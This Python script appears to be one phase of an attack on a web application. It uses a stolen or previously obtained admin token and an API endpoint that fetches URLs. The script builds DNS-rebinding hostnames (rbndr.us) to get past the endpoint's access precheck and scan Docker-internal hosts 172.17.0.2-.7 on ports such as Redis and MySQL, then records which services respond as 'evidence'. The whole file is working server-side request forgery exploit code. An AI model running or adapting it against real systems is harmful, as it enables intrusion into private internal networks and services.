#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""phase20c: focused probe of docker0 siblings 172.17.0.2-.7 (potential containers)."""
import json, os, sys, time, threading
from concurrent.futures import ThreadPoolExecutor
HERE = os.path.dirname(os.path.abspath(__file__)); ROOT = os.path.dirname(HERE)
sys.path.insert(0, os.path.join(ROOT, "phase4"))
from bbr_client import send, jbody
P = "http://127.0.0.1:7897"
T = open(os.path.join(ROOT, "phase15", "admin_token.txt"), encoding="utf-8").read().strip()
PUB_HEX = "68f89c4b"
IPS = ["172.17.0.%d" % i for i in range(2, 8)]
PORTS = [80, 3000, 3306, 6379, 8080, 9000]
MAX_ATTEMPTS = 4
OUT = os.path.join(HERE, "evidence", "p20c_docker_siblings.json")
lock = threading.Lock()
results = []


def hexip(ip):
    return "".join("%02x" % int(x) for x in ip.split("."))


def classify(j, ip):
    msg = ((j or {}).get("msg") or "")
    if "不允许访问" in msg: return "blocked_precheck", msg
    if "状态码 418" in msg: return "vps_leg_418", msg
    if "ECONNREFUSED" in msg:
        return ("internal_closed" if ip in msg else "public_closed"), msg
    if "Parse Error" in msg or "Expected HTTP" in msg: return "internal_nonhttp", msg
    if "状态码" in msg:
        try:
            code = int(msg.split("状态码")[1].strip().split()[0])
        except Exception:
            code = None
        return "internal_http_%s" % code, msg
    if (j or {}).get("code") == 0: return "internal_http_200", msg
    if "network timeout" in msg: return "timeout", msg
    return "other", msg


def probe(ip, port):
    host = "%s.%s.rbndr.us" % (hexip(ip), PUB_HEX)
    url = "http://%s:%d/" % (host, port)
    events = []
    verdict = None
    for i in range(MAX_ATTEMPTS):
        t0 = time.time()
        try:
            r = send("POST", "/api/caiji/xianyu", token=T, json_body={"url": url}, proxy=P, timeout=40)
            j = jbody(r, 500); ms = r.get("ms")
        except Exception as e:
            j = {"err": str(e)}; ms = int((time.time() - t0) * 1000)
        cls, msg = classify(j, ip)
        events.append({"i": i, "ms": ms, "cls": cls, "msg": (msg or "")[:140], "data": (j or {}).get("data") if cls == "internal_http_200" else None})
        print(ip, port, i, ms, cls, (msg or "")[:80], flush=True)
        if cls.startswith("internal_"):
            verdict = cls
            break
        time.sleep(0.1)
    rec = {"ip": ip, "port": port, "verdict": verdict or "inconclusive", "events": events}
    with lock:
        results.append(rec)
        json.dump(results, open(OUT, "w", encoding="utf-8"), ensure_ascii=False, indent=1)
    return rec


jobs = [(ip, port) for ip in IPS for port in PORTS]
with ThreadPoolExecutor(max_workers=6) as ex:
    list(ex.map(lambda a: probe(*a), jobs))
print("saved", OUT, flush=True)
